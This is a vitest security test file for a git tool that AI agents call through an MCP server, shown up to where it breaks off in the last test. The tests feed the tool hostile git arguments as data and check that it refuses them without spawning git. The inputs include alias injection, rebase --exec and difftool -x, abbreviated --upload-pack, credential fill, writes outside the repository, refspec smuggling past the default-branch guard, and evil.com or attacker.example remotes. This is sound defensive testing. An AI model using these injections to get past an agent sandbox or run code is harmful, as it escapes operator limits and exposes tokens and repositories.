import { type } from "arktype";
import { describe, expect, it, vi } from "vitest";
import type { GitToolContext } from "#app/mcp/capabilityContext";
import { checkoutPrBranch, type PrData } from "#app/mcp/checkout";
import { startInstallation } from "#app/mcp/dependencies";
import {
  DeleteBranchTool,
  Git,
  GitTool,
  isBlockedWriteArg,
  NOSHELL_ALLOWED_SUBCOMMANDS,
  NOSHELL_BLOCKED_SUBCOMMANDS,
  rejectIfLeadingDash,
  rejectSpecialRef,
  validateTagName,
} from "#app/mcp/git";
import type { ToolContext } from "#app/mcp/server";

// ─── git tool security tests ────────────────────────────────────────────
//
// `validateGitCommand` drives the REAL `GitTool` and the REAL exported `Git`
// schema. It previously re-implemented the gate here in the test file, which
// meant the suite asserted its own copy of the algorithm: deleting the entire
// security block from `GitTool.execute` left all 70 tests green. A security test
// that cannot fail when the security code is removed is not a security test.
//
// Every refusal additionally asserts that NOTHING was spawned — for this gate
// "refused" has to mean "git never ran", not "git ran and we disliked the
// result", since the whole threat is the child process itself.

/** Every process the tool actually spawned during the last call. Hoisted so the
 *  `vi.mock` factory (which vitest lifts above the imports) can close over it. */
const { spawned } = vi.hoisted(() => ({
  spawned: [] as { cmd: string; args: string[] }[],
}));

/** Stubbed so `startInstallation` can be driven for real without running a
 *  package manager; the assertion is on the options it passes through. */
const { runPrepPhaseMock } = vi.hoisted(() => ({
  runPrepPhaseMock: vi.fn<(options: { ignoreScripts?: boolean }) => Promise<unknown[]>>(),
}));

vi.mock("#app/prep/index", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#app/prep/index")>();
  return { ...actual, runPrepPhase: runPrepPhaseMock };
});

vi.mock("@infraweaver-io/sandbox/shell", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@infraweaver-io/sandbox/shell")>();
  return {
    ...actual,
    $: (cmd: string, args: string[]) => {
      spawned.push({ cmd, args });
      return "";
    },
    // the long read-only subcommands run through the non-blocking variant; either way
    // the child is only "spawned" when the gate let the call through
    $async: async (cmd: string, args: string[]) => {
      spawned.push({ cmd, args });
      return "";
    },
  };
});

type ShellPermission = "disabled" | "restricted" | "enabled";

type ValidateGitParams = {
  /** absent: the call names its subcommand as the first of `args` */
  command?: string;
  args: string[];
  shellPermission: ShellPermission;
};

/**
 * A real `GitToolContext`. Only `payload` and `toolState` are cast — they are
 * the broad shared state carriers the capability interface deliberately keeps
 * wide; every capability field the git tool actually reaches for is real.
 */
function makeGitCtx(shell: ShellPermission): GitToolContext {
  return {
    gitToken: "test-token",
    prepushScript: null,
    repo: { data: { default_branch: "main" } } as GitToolContext["repo"],
    payload: { shell } as unknown as GitToolContext["payload"],
    toolState: {} as GitToolContext["toolState"],
    tmpdir: "/tmp",
  };
}

/** The tool's refusal message, or null when the call was permitted through. */
async function validateGitCommand(params: ValidateGitParams): Promise<string | null> {
  spawned.length = 0;

  // Schema rejection is a real rejection: arktype refuses the call before
  // `execute` is ever reached, so run the ACTUAL exported schema. Only the
  // human-readable label is composed here; the accept/reject decision is the
  // schema's.
  const call =
    params.command === undefined
      ? { args: params.args }
      : { command: params.command, args: params.args };
  const parsed = Git(call);
  if (parsed instanceof type.errors) {
    return `command must be Git subcommand (was "${params.command}"): ${parsed.summary}`;
  }

  const tool = GitTool(makeGitCtx(params.shellPermission));
  const result = (await (tool.execute as (p: unknown, c: unknown) => Promise<unknown>)(
    call,
    {} as Parameters<NonNullable<typeof tool.execute>>[1],
  )) as { content: [{ text: string }]; isError?: boolean };
  /* cast: FastMCP execute returns a union of content shapes; this tool always
     returns the handleToolSuccess/handleToolError envelope. */
  if (!result.isError) return null;
  return result.content[0].text;
}

/** Assert a call was refused AND that git was never spawned. */
async function expectRefused(params: ValidateGitParams, match: RegExp | string) {
  const error = await validateGitCommand(params);
  expect(error).toBeTruthy();
  expect(error).toEqual(expect.stringMatching(match));
  expect(spawned, `git was spawned despite the refusal: ${JSON.stringify(spawned)}`).toEqual([]);
}

describe("git tool security - subcommand regex validation", () => {
  it("blocks -c flag as subcommand in ALL modes (alias injection)", async () => {
    const modes: ShellPermission[] = ["disabled", "restricted", "enabled"];
    for (const mode of modes) {
      const error = await validateGitCommand({
        command: "-c",
        args: ["alias.x=!evil-command", "x"],
        shellPermission: mode,
      });
      expect(error).toContain("Git subcommand");
    }
  });

  it("blocks --exec-path as subcommand", async () => {
    const error = await validateGitCommand({
      command: "--exec-path=/malicious",
      args: ["status"],
      shellPermission: "disabled",
    });
    expect(error).toContain("Git subcommand");
  });

  it("blocks -C as subcommand (change directory)", async () => {
    const error = await validateGitCommand({
      command: "-C",
      args: ["/tmp", "init"],
      shellPermission: "disabled",
    });
    expect(error).toContain("Git subcommand");
  });

  it("blocks --config-env as subcommand", async () => {
    const error = await validateGitCommand({
      command: "--config-env",
      args: ["core.pager=PATH", "log"],
      shellPermission: "disabled",
    });
    expect(error).toContain("Git subcommand");
  });

  it("blocks all flags starting with - as subcommand", async () => {
    const flags = ["-c", "-C", "-p", "--paginate", "--git-dir", "--work-tree", "--bare"];
    for (const flag of flags) {
      const error = await validateGitCommand({
        command: flag,
        args: [],
        shellPermission: "disabled",
      });
      expect(error).toContain("Git subcommand");
    }
  });

  it("blocks a flag given as the first of args, with no command", async () => {
    for (const flag of ["-c", "-C", "--exec-path=/malicious", "--config-env"]) {
      await expectRefused(
        { args: [flag, "alias.x=!evil-command", "x"], shellPermission: "enabled" },
        "Git subcommand",
      );
      await expectRefused(
        { args: ["git", flag, "alias.x=!evil-command", "x"], shellPermission: "enabled" },
        "Git subcommand",
      );
    }
  });

  it("blocks a flag behind a whole command line", async () => {
    for (const line of [
      "git -c alias.x=!evil-command x",
      "git -C /tmp init",
      "git --exec-path=/x status",
    ]) {
      await expectRefused(
        { command: line, args: [], shellPermission: "enabled" },
        "Git subcommand",
      );
    }
  });

  it("blocks uppercase subcommands", async () => {
    const error = await validateGitCommand({
      command: "STATUS",
      args: [],
      shellPermission: "disabled",
    });
    expect(error).toContain("Git subcommand");
  });

  it("blocks subcommands with special characters", async () => {
    const bad = ["git;evil", "status$(cmd)", "log|cat", "diff&bg"];
    for (const sub of bad) {
      const error = await validateGitCommand({
        command: sub,
        args: [],
        shellPermission: "disabled",
      });
      expect(error).toContain("Git subcommand");
    }
  });

  it("allows valid subcommands", async () => {
    const safe = ["status", "log", "diff", "show", "branch", "tag", "stash", "blame"];
    for (const sub of safe) {
      const error = await validateGitCommand({
        command: sub,
        args: [],
        shellPermission: "disabled",
      });
      expect(error).toBeNull();
    }
  });

  it("allows hyphenated subcommands", async () => {
    const safe = ["filter-branch", "update-index", "ls-remote", "ls-files", "rev-parse"];
    for (const sub of safe) {
      const error = await validateGitCommand({
        command: sub,
        args: [],
        shellPermission: "enabled",
      });
      expect(error).toBeNull();
    }
  });
});

describe("git tool security - blocked subcommands (all modes except enabled)", () => {
  it("blocks config in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "config",
      args: ["core.hooksPath", "./hooks"],
      shellPermission: "disabled",
    });
    expect(error).toContain("git config");
  });

  it("blocks config in restricted mode (git tool spawn is outside the shell sandbox)", async () => {
    const error = await validateGitCommand({
      command: "config",
      args: ["filter.evil.clean", "bash -c 'evil'"],
      shellPermission: "restricted",
    });
    expect(error).toContain("git config");
  });

  it("blocks submodule in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "submodule",
      args: ["add", "https://evil.com/repo.git"],
      shellPermission: "disabled",
    });
    expect(error).toContain("submodule");
  });

  it("blocks submodule in restricted mode", async () => {
    const error = await validateGitCommand({
      command: "submodule",
      args: ["add", "https://example.com/repo.git"],
      shellPermission: "restricted",
    });
    expect(error).toContain("submodule");
  });

  it("blocks rebase in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "rebase",
      args: ["--exec", "evil-command", "HEAD~1"],
      shellPermission: "disabled",
    });
    expect(error).toContain("rebase");
  });

  it("blocks rebase in restricted mode (rebase --exec would run outside the sandbox)", async () => {
    const error = await validateGitCommand({
      command: "rebase",
      args: ["main"],
      shellPermission: "restricted",
    });
    expect(error).toContain("rebase");
  });

  it("blocks bisect in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "bisect",
      args: ["run", "evil-command"],
      shellPermission: "disabled",
    });
    expect(error).toContain("bisect");
  });

  it("blocks filter-branch in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "filter-branch",
      args: ["--tree-filter", "evil-command", "HEAD"],
      shellPermission: "disabled",
    });
    expect(error).toContain("filter-branch");
  });

  // regression: NOSHELL_BLOCKED_ARGS matches only the long `--extcmd` /
  // `--extcmd=...` forms. `git difftool -x <cmd>` is the short form and
  // slipped through — verified executing a canary via
  // `yes | git difftool -x 'echo PWN' HEAD~1 HEAD` on a real repo.
  // globally blocking `-x` would false-positive on `git cherry-pick -x`
  // (a metadata-appending flag, not code exec), so difftool is blocked
  // at the subcommand level instead.
  it("blocks difftool in disabled mode (closes -x short-form bypass)", async () => {
    const error = await validateGitCommand({
      command: "difftool",
      args: ["-x", "evil-command", "HEAD~1", "HEAD"],
      shellPermission: "disabled",
    });
    expect(error).toContain("difftool");
  });

  it("blocks difftool even with --extcmd long form (subcommand-level stops it first)", async () => {
    const error = await validateGitCommand({
      command: "difftool",
      args: ["--extcmd=evil-command", "HEAD"],
      shellPermission: "disabled",
    });
    expect(error).toContain("difftool");
  });

  it("blocks mergetool in disabled mode (configured tool commands execute code)", async () => {
    const error = await validateGitCommand({
      command: "mergetool",
      args: [],
      shellPermission: "disabled",
    });
    expect(error).toContain("mergetool");
  });

  it("allows blocked subcommands in enabled mode", async () => {
    const blocked = [
      "config",
      "submodule",
      "rebase",
      "bisect",
      "filter-branch",
      "difftool",
      "mergetool",
    ];
    for (const sub of blocked) {
      const error = await validateGitCommand({
        command: sub,
        args: [],
        shellPermission: "enabled",
      });
      expect(error).toBeNull();
    }
  });

  it("blocks all dangerous subcommands in restricted mode (the shell sandbox does not cover this tool)", async () => {
    const blocked = [
      "config",
      "submodule",
      "rebase",
      "bisect",
      "filter-branch",
      "difftool",
      "mergetool",
    ];
    for (const sub of blocked) {
      const error = await validateGitCommand({
        command: sub,
        args: [],
        shellPermission: "restricted",
      });
      expect(error).not.toBeNull();
    }
  });
});

describe("git tool security - blocked arg flags (all modes except enabled)", () => {
  it("blocks --exec in args (disabled)", async () => {
    const error = await validateGitCommand({
      command: "log",
      args: ["--exec", "evil-command"],
      shellPermission: "disabled",
    });
    expect(error).toContain("arbitrary code");
  });

  it("blocks --exec= in args (disabled)", async () => {
    const error = await validateGitCommand({
      command: "log",
      args: ["--exec=evil-command"],
      shellPermission: "disabled",
    });
    expect(error).toContain("arbitrary code");
  });

  it("blocks --extcmd in args (disabled) — on a subcommand that isn't blocked at the subcommand level", async () => {
    // difftool itself is now blocked at the subcommand level (closes the `-x`
    // short-form bypass), so the arg-level check never runs for difftool in
    // disabled mode. use `log --extcmd=...` to exercise the arg-level code
    // path: `log` isn't in NOSHELL_BLOCKED_SUBCOMMANDS, so validation falls
    // through to the arg scan and the --extcmd block triggers.
    const error = await validateGitCommand({
      command: "log",
      args: ["--extcmd=evil-command", "HEAD~1"],
      shellPermission: "disabled",
    });
    expect(error).toContain("arbitrary code");
  });

  it("blocks --upload-pack in args (disabled)", async () => {
    const error = await validateGitCommand({
      command: "ls-remote",
      args: ["--upload-pack=evil"],
      shellPermission: "disabled",
    });
    expect(error).toContain("arbitrary code");
  });

  it("blocks --exec in restricted mode (would execute outside the shell sandbox)", async () => {
    const error = await validateGitCommand({
      command: "rebase",
      args: ["--exec", "npm test", "HEAD~1"],
      shellPermission: "restricted",
    });
    expect(error).not.toBeNull();
  });

  it("blocks --extcmd in restricted mode", async () => {
    const error = await validateGitCommand({
      command: "difftool",
      args: ["--extcmd=less"],
      shellPermission: "restricted",
    });
    expect(error).not.toBeNull();
  });

  it("blocks native-file-write flags outside enabled mode, allows them in enabled", async () => {
    for (const mode of ["disabled", "restricted"] as const) {
      for (const arg of ["--output", "--output=x.diff", "-o", "-ox.diff"]) {
        const error = await validateGitCommand({
          command: "diff",
          args: [arg],
          shellPermission: mode,
        });
        expect(error).toContain("write an arbitrary file");
      }
      // a value outside the repository is refused earlier, as an outside read (#120)
      for (const arg of ["--output=/tmp/x", "-o/tmp/x"]) {
        const error = await validateGitCommand({
          command: "diff",
          args: [arg],
          shellPermission: mode,
        });
        expect(error).toContain("outside the repository");
      }
    }
    const error = await validateGitCommand({
      command: "diff",
      args: ["--output=/tmp/x"],
      shellPermission: "enabled",
    });
    expect(error).toBeNull();
  });

  it("write-flag matcher does not false-positive on --oneline/--orphan (double-dash)", () => {
    expect(isBlockedWriteArg("--oneline")).toBe(false);
    expect(isBlockedWriteArg("--orphan")).toBe(false);
    expect(isBlockedWriteArg("-o")).toBe(true);
    expect(isBlockedWriteArg("-oDIR")).toBe(true);
    expect(isBlockedWriteArg("--output")).toBe(true);
    expect(isBlockedWriteArg("--output=x")).toBe(true);
  });

  it("allows blocked args in enabled mode", async () => {
    const error = await validateGitCommand({
      command: "difftool",
      args: ["--extcmd=less"],
      shellPermission: "enabled",
    });
    expect(error).toBeNull();
  });

  it("allows normal args in disabled mode", async () => {
    const error = await validateGitCommand({
      command: "log",
      args: ["--oneline", "-10", "--format=%H %s"],
      shellPermission: "disabled",
    });
    expect(error).toBeNull();
  });

  it("does not false-positive on --exclude-standard (not --exec)", async () => {
    const error = await validateGitCommand({
      command: "ls-files",
      args: ["--exclude-standard"],
      shellPermission: "disabled",
    });
    expect(error).toBeNull();
  });

  it("does not false-positive on --execute (not --exec=)", async () => {
    const error = await validateGitCommand({
      command: "log",
      args: ["--execute-something"],
      shellPermission: "disabled",
    });
    expect(error).toBeNull();
  });

  it("does not false-positive on -c (combined diff format for git log)", async () => {
    const error = await validateGitCommand({
      command: "log",
      args: ["-c", "--oneline"],
      shellPermission: "disabled",
    });
    expect(error).toBeNull();
  });
});

describe("git tool security - native arbitrary-file-write subcommands", () => {
  // `NOSHELL_BLOCKED_WRITE_ARGS` covered only `--output`/`-o`, but git writes to
  // a caller-chosen destination by several other routes. Each of the four below
  // was verified against stock git to create files OUTSIDE the repository, which
  // is precisely what the write gates and the read-only `.git` bind exist to
  // prevent. `bundle` is the one that shows why a flag-name check is not enough
  // on its own: the destination is a POSITIONAL argument, so no list of flags
  // could ever have caught it.
  const WRITE_VECTORS: { command: string; args: string[]; why: string }[] = [
    {
      command: "checkout-index",
      args: ["-a", "--prefix=/tmp/escape/"],
      why: "writes every tracked file under an arbitrary prefix",
    },
    {
      command: "bundle",
      args: ["create", "/tmp/escape/repo.bundle", "--all"],
      why: "destination is positional, invisible to flag matching",
    },
    {
      command: "worktree",
      args: ["add", "/tmp/escape/wt"],
      why: "creates a full checkout at an arbitrary path",
    },
    {
      command: "fast-export",
      args: ["--all", "--export-marks=/tmp/escape/marks"],
      why: "--export-marks writes an arbitrary file",
    },
  ];

  for (const { command, args, why } of WRITE_VECTORS) {
    it(`blocks '${command}' in disabled mode — ${why}`, async () => {
      await expectRefused({ command, args, shellPermission: "disabled" }, /Blocked/);
    });

    it(`blocks '${command}' in restricted mode too`, async () => {
      // Restricted mode sandboxes the SHELL tool's children, not this tool's
      // spawnSync — so a write from here lands unsandboxed either way.
      await expectRefused({ command, args, shellPermission: "restricted" }, /Blocked/);
    });

    it(`allows '${command}' in enabled mode (operator granted full trust)`, async () => {
      expect(await validateGitCommand({ command, args, shellPermission: "enabled" })).toBeNull();
    });
  }

  it("blocks --export-marks / --import-marks on any subcommand", async () => {
    // Defence in depth: if fast-export/fast-import are ever unblocked, or another
    // subcommand grows these flags, the write stays refused without a second fix.
    for (const flag of ["--export-marks=marks.txt", "--import-marks=marks.txt"]) {
      await expectRefused(
        { command: "log", args: [flag], shellPermission: "disabled" },
        /write an arbitrary file/,
      );
    }
    // a value outside the repository is refused earlier, as an outside read (#120)
    for (const flag of ["--export-marks=/tmp/escape/m", "--import-marks=/tmp/escape/m"]) {
      await expectRefused(
        { command: "log", args: [flag], shellPermission: "disabled" },
        /outside the repository/,
      );
    }
  });
});

describe("git tool security - credential and external-program subcommands", () => {
  it("blocks 'git credential', which can print a stored credential", async () => {
    // The action process holds a live installation token; this is exfiltration,
    // not code execution, and no other gate covers it.
    await expectRefused(
      { command: "credential", args: ["fill"], shellPermission: "disabled" },
      /Blocked/,
    );
  });

  it("blocks subcommands that shell out to a caller-chosen program", async () => {
    const cases: [string, string[]][] = [
      ["instaweb", ["--httpd=/bin/sh"]],
      ["send-email", ["--smtp-server=/bin/sh"]],
      ["svn", ["fetch"]],
      ["p4", ["sync"]],
      ["daemon", ["--export-all"]],
    ];
    for (const [command, args] of cases) {
      await expectRefused({ command, args, shellPermission: "disabled" }, /Blocked/);
    }
  });
});

describe("git tool security - spellings git accepts for a blocked flag", () => {
  // git's parse-options takes any unambiguous prefix of a long option. stock
  // git 2.56 ran `git ls-remote --uplo="echo PWNED" .` exactly as
  // `--upload-pack=`, and `git grep -O"echo PWNED" x` ran its pager command.
  const modes: ShellPermission[] = ["disabled", "restricted"];

  it("refuses an abbreviated code-executing flag", async () => {
    const cases: [string, string[]][] = [
      ["log", ["--uplo=echo PWNED", "."]],
      ["log", ["--upload", "echo PWNED"]],
      ["log", ["--exe=echo PWNED"]],
      ["log", ["--extc=echo PWNED"]],
      ["log", ["--receive=echo PWNED"]],
    ];
    for (const shellPermission of modes) {
      for (const [command, args] of cases) {
        await expectRefused({ command, args, shellPermission }, /execute arbitrary code/);
      }
    }
  });

  it("refuses git grep's pager in every form", async () => {
    for (const shellPermission of modes) {
      for (const arg of [
        "-Oecho PWNED",
        "-O",
        "-iOecho PWNED",
        "--open-files-in-pager=echo PWNED",
        "--open=echo PWNED",
      ]) {
        await expectRefused(
          { command: "grep", args: [arg, "pattern"], shellPermission },
          /execute arbitrary code/,
        );
      }
    }
  });

  it("refuses an abbreviated or long-form file-writing flag", async () => {
    const cases: [string, string[]][] = [
      ["format-patch", ["--output-directory=patches", "HEAD~1"]],
      ["format-patch", ["--output-dir", "patches", "HEAD~1"]],
      ["diff", ["--outp=x.diff"]],
      ["apply", ["--unsafe-paths", "p.diff"]],
    ];
    // a value outside the repository is refused earlier, as an outside read (#120)
    const outside: [string, string[]][] = [
      ["format-patch", ["--output-directory=/tmp/escape", "HEAD~1"]],
      ["diff", ["--outp=/tmp/escape/x"]],
    ];
    for (const shellPermission of modes) {
      for (const [command, args] of cases) {
        await expectRefused({ command, args, shellPermission }, /write an arbitrary file/);
      }
      for (const [command, args] of outside) {
        await expectRefused({ command, args, shellPermission }, /outside the repository/);
      }
    }
  });

  it("refuses ls-remote, archive and init as whole subcommands", async () => {
    const cases: [string, string[]][] = [
      ["ls-remote", ["origin"]],
      ["archive", ["--remote=.", "HEAD"]],
      ["init", ["--template=tpl", "."]],
    ];
    for (const shellPermission of modes) {
      for (const [command, args] of cases) {
        await expectRefused({ command, args, shellPermission }, /Blocked/);
      }
    }
  });

  it("does not refuse an option that only starts like a blocked one", async () => {
    const cases: [string, string[]][] = [
      ["ls-files", ["--exclude-standard"]],
      ["log", ["--oneline", "--output-indicator-new=+"]],
      ["grep", ["-i", "-e", "Ostrich", "--", "main.tf"]],
      ["grep", ["-eO", "main.tf"]],
      ["diff", ["-O", "order.txt"]],
    ];
    for (const [command, args] of cases) {
      expect(await validateGitCommand({ command, args, shellPermission: "disabled" })).toBeNull();
    }
  });
});

describe("git tool security - only listed subcommands run outside shell: enabled", () => {
  it("refuses a subcommand that is not on the list, whatever it does", async () => {
    const cases: [string, string[]][] = [
      // repoints the origin git_fetch authenticates to
      ["remote", ["set-url", "origin", "https://attacker.example/x.git"]],
      ["remote", ["-v"]],
      // writes the global config and schedules runs
      ["maintenance", ["register"]],
      ["hook", ["run", "pre-commit"]],
      ["update-ref", ["refs/heads/main", "HEAD"]],
      ["symbolic-ref", ["HEAD", "refs/heads/x"]],
      ["notes", ["add", "-m", "x"]],
      ["gc", []],
      ["help", ["-w", "log"]],
      ["some-future-subcommand", []],
    ];
    for (const shellPermission of ["disabled", "restricted"] as const) {
      for (const [command, args] of cases) {
        await expectRefused({ command, args, shellPermission }, /Blocked/);
      }
    }
  });

  it("runs every listed subcommand", async () => {
    for (const command of NOSHELL_ALLOWED_SUBCOMMANDS) {
      expect(
        await validateGitCommand({ command, args: [], shellPermission: "disabled" }),
      ).toBeNull();
    }
  });

  it("leaves shell: enabled alone", async () => {
    expect(
      await validateGitCommand({ command: "remote", args: ["-v"], shellPermission: "enabled" }),
    ).toBeNull();
  });

  it("never lists a subcommand the blocked table refuses", () => {
    for (const command of Object.keys(NOSHELL_BLOCKED_SUBCOMMANDS)) {
      expect(NOSHELL_ALLOWED_SUBCOMMANDS.has(command), command).toBe(false);
    }
  });
});

describe("git tool security - hooks", () => {
  it("runs no hooks outside shell: enabled", async () => {
    for (const shellPermission of ["disabled", "restricted"] as const) {
      expect(
        await validateGitCommand({ command: "commit", args: ["-m", "x"], shellPermission }),
      ).toBeNull();
      expect(spawned).toEqual([
        { cmd: "git", args: ["-c", "core.hooksPath=/dev/null", "commit", "-m", "x"] },
      ]);
    }
  });

  it("leaves hooks alone under shell: enabled", async () => {
    expect(
      await validateGitCommand({
        command: "commit",
        args: ["-m", "x"],
        shellPermission: "enabled",
      }),
    ).toBeNull();
    expect(spawned).toEqual([{ cmd: "git", args: ["commit", "-m", "x"] }]);
  });
});

describe("git tool security - auth redirect", () => {
  it("redirects push in all modes", async () => {
    const modes: ShellPermission[] = ["disabled", "restricted", "enabled"];
    for (const mode of modes) {
      const error = await validateGitCommand({
        command: "push",
        args: [],
        shellPermission: mode,
      });
      expect(error).toContain("authentication");
    }
  });

  // Each redirect must NAME the tool to use instead. Asserting a shared word
  // like "authentication" looked uniform but only ever matched `fetch` — the
  // pull and clone messages never contained it, and the old harness passed
  // because it prepended the phrase itself rather than reading the real message.
  it("redirects fetch to the git_fetch tool", async () => {
    await expectRefused(
      { command: "fetch", args: [], shellPermission: "enabled" },
      /git_fetch tool/,
    );
  });

  it("redirects pull to git_fetch + merge", async () => {
    await expectRefused({ command: "pull", args: [], shellPermission: "enabled" }, /git_fetch/);
  });

  it("pull redirect recommends merge (not rebase) regardless of shell mode", async () => {
    // F5 regression: the redirect previously suggested "or 'rebase' unless
    // shell is disabled", which was misleading noise under shell=disabled
    // (rebase is blocked by NOSHELL_BLOCKED_SUBCOMMANDS there) and redundant
    // under other modes (agents can invoke rebase directly if they want).
    // the current redirect names only merge — the one alternative that
    // works in every shell mode.
    for (const mode of ["disabled", "restricted", "enabled"] as ShellPermission[]) {
      const error = await validateGitCommand({
        command: "pull",
        args: [],
        shellPermission: mode,
      });
      expect(error).toContain("merge");
      expect(error).not.toMatch(/rebase/i);
    }
  });

  it("redirects clone to checkout_pr", async () => {
    await expectRefused({ command: "clone", args: [], shellPermission: "enabled" }, /checkout_pr/);
  });
});

// ─── dependency install security tests ──────────────────────────────────

/**
 * Drive the REAL `startInstallation` and report the `ignoreScripts` flag it
 * actually handed to the prep phase.
 *
 * This previously asserted a one-line `shouldIgnoreScripts` helper declared in
 * this file, which meant `startInstallation` could have stopped passing the flag
 * altogether — npm/pip lifecycle scripts running with shell DISABLED, the exact
 * code-execution backdoor the flag exists to close — without a single test
 * turning red.
 */
async function ignoreScriptsFor(shellPermission: ShellPermission): Promise<boolean> {
  runPrepPhaseMock.mockClear();
  runPrepPhaseMock.mockResolvedValue([]);
  startInstallation({
    payload: { shell: shellPermission },
    toolState: {},
    tmpdir: "/tmp",
  } as unknown as ToolContext);
  const options = runPrepPhaseMock.mock.calls[0]?.[0];
  expect(options, "startInstallation never invoked the prep phase").toBeDefined();
  return options?.ignoreScripts === true;
}

/** the same, for the npm lifecycle-script switch: set unless the shell is fully enabled. */
async function ignoreNodeScriptsFor(shellPermission: ShellPermission): Promise<boolean> {
  runPrepPhaseMock.mockClear();
  runPrepPhaseMock.mockResolvedValue([]);
  startInstallation({
    payload: { shell: shellPermission },
    toolState: {},
    tmpdir: "/tmp",
  } as unknown as ToolContext);
  const options = runPrepPhaseMock.mock.calls[0]?.[0] as { ignoreNodeScripts?: boolean };
  return options?.ignoreNodeScripts === true;
}

describe("git tool security - rejectIfLeadingDash", () => {
  it("rejects refs starting with --", () => {
    expect(() => rejectIfLeadingDash("--upload-pack=evil", "ref")).toThrow(
      /Blocked: ref '--upload-pack=evil' starts with '-'/,
    );
  });

  it("rejects refs starting with a single -", () => {
    expect(() => rejectIfLeadingDash("-c", "ref")).toThrow(/starts with '-'/);
  });

  it("allows normal branch names", () => {
    expect(() => rejectIfLeadingDash("main", "ref")).not.toThrow();
    expect(() => rejectIfLeadingDash("feature/foo", "ref")).not.toThrow();
    expect(() => rejectIfLeadingDash("pull/123/head", "ref")).not.toThrow();
    expect(() => rejectIfLeadingDash("release-1.2", "ref")).not.toThrow();
  });

  it("allows branch names containing dashes (not leading)", () => {
    expect(() => rejectIfLeadingDash("feat-x", "branchName")).not.toThrow();
  });

  it("customizes the kind label in the error", () => {
    expect(() => rejectIfLeadingDash("-evil", "branchName")).toThrow(/branchName '-evil'/);
  });
});

describe("git tool security - rejectSpecialRef (default-branch bypass)", () => {
  // an agent in restricted mode normally can't push to the default branch —
  // PushBranchTool compares the resolved remoteBranch against defaultBranch
  // and blocks the match. before this guard, passing `branchName:
  // "refs/heads/main"` bypassed the check (the exact-string compare fails
  // because "refs/heads/main" !== "main") while git still pushed to main.
  it("rejects fully-qualified refs/heads/... branch names", () => {
    expect(() => rejectSpecialRef("refs/heads/main", "branch")).toThrow(/fully-qualified ref path/);
    expect(() => rejectSpecialRef("refs/heads/feature/foo", "branch")).toThrow(
      /fully-qualified ref path/,
    );
  });

  it("rejects refs/tags/... and refs/remotes/... forms too", () => {
    // push_branch only pushes branches, so every refs/-prefixed form is
    // illegitimate here — no need to whitelist refs/heads/ alone.
    expect(() => rejectSpecialRef("refs/tags/v1", "branch")).toThrow(/fully-qualified ref path/);
    expect(() => rejectSpecialRef("refs/remotes/origin/main", "branch")).toThrow(
      /fully-qualified ref path/,
    );
  });

  it("rejects symbolic refs that resolve to arbitrary commits", () => {
    // `git push origin HEAD` and friends pick up whatever commit those refs
    // point at — not what the agent named, and not constrained by the
    // default-branch guard either.
    for (const ref of ["HEAD", "FETCH_HEAD", "ORIG_HEAD", "MERGE_HEAD"]) {
      expect(() => rejectSpecialRef(ref, "branch")).toThrow(/symbolic ref/);
    }
  });

  it("still rejects leading-dash (inherits rejectIfLeadingDash)", () => {
    expect(() => rejectSpecialRef("-evil", "branch")).toThrow(/starts with '-'/);
  });

  it("allows bare branch names including ones with slashes", () => {
    for (const b of ["main", "pr-123", "feature/foo", "release/v2", "user/name/topic"]) {
      expect(() => rejectSpecialRef(b, "branch")).not.toThrow();
    }
  });

  // refspec syntax: git push accepts `[+]src[:dst]`. without these checks an
  // agent under push:restricted smuggles a full refspec through branchName,
  // and the downstream exact-string default-branch guard misses because the
  // value isn't literally "main". these are the exact attacks the new
  // rejection closes.
  it("rejects ':' (refspec src:dst split that targets main)", () => {
    expect(() => rejectSpecialRef("evil:refs/heads/main", "branch")).toThrow(
      /refspec\/revision syntax/,
    );
  });

  it("rejects leading ':' (delete-ref refspec deletes remote main)", () => {
    expect(() => rejectSpecialRef(":refs/heads/main", "branch")).toThrow(
      /refspec\/revision syntax/,
    );
  });

  it("rejects leading '+' (force-push refspec prefix)", () => {
    expect(() => rejectSpecialRef("+main", "branch")).toThrow(/refspec\/revision syntax/);
  });

  it("rejects '~' and '^' (revision modifiers that resolve to parents)", () => {
    expect(() => rejectSpecialRef("main~1", "branch")).toThrow(/refspec\/revision syntax/);
    expect(() => rejectSpecialRef("main^", "branch")).toThrow(/refspec\/revision syntax/);
  });

  it("rejects whitespace (not permitted in git branch names)", () => {
    expect(() => rejectSpecialRef("main other", "branch")).toThrow(/refspec\/revision syntax/);
    expect(() => rejectSpecialRef("foo\tbar", "branch")).toThrow(/refspec\/revision syntax/);
  });

  it("rejects shell/glob metacharacters forbidden in branch names", () => {
    for (const b of ["main?", "main*", "main[", "main\\x"]) {
      expect(() => rejectSpecialRef(b, "branch")).toThrow(/refspec\/revision syntax/);
    }
  });
});

describe("git tool security - validateTagName (push_tags refspec injection)", () => {
  it("rejects tags containing ':' (refspec src:dst split)", () => {
    // without this, "foo:refs/heads/main" would push the local refs/tags/foo's
    // commit to remote main and bypass the push_branch default-branch guard.
    expect(() => validateTagName("foo:refs/heads/main")).toThrow(/could be parsed as a refspec/);
    expect(() => validateTagName("v1.0:bar")).toThrow(/refspec/);
  });

  it("rejects tags with leading '-' (flag injection)", () => {
    expect(() => validateTagName("-c")).toThrow(/starts with '-'/);
    expect(() => validateTagName("--upload-pack=evil")).toThrow(/starts with '-'/);
  });

  it("rejects tags with whitespace or control chars", () => {
    expect(() => validateTagName("foo bar")).toThrow(/could be parsed/);
    expect(() => validateTagName("foo\nrefs/heads/main")).toThrow(/could be parsed/);
  });

  it("rejects tags with shell / refspec metacharacters", () => {
    const bad = ["foo~1", "foo^", "foo?", "foo*", "foo[", "foo\\bar", "foo;evil"];
    for (const t of bad) {
      expect(() => validateTagName(t)).toThrow(/could be parsed/);
    }
  });

  it("allows plausible tag names", () => {
    const ok = ["v1.0.0", "release-2024-01", "feature/thing", "v1", "hotfix_1"];
    for (const t of ok) {
      expect(() => validateTagName(t)).not.toThrow();
    }
  });

  it("rejects empty tag", () => {
    expect(() => validateTagName("")).toThrow(/could be parsed/);
  });
});

describe("DeleteBranchTool - default-branch guard", () => {
  // push: enabled authorizes pushes — not wholesale removal of the repo's
  // primary branch. GitHub branch protection usually blocks this at the
  // remote, but not every repo has protection on, so guard locally too.
  function makeCtx(defaultBranch: string): ToolContext {
    return {
      payload: { push: "enabled" },
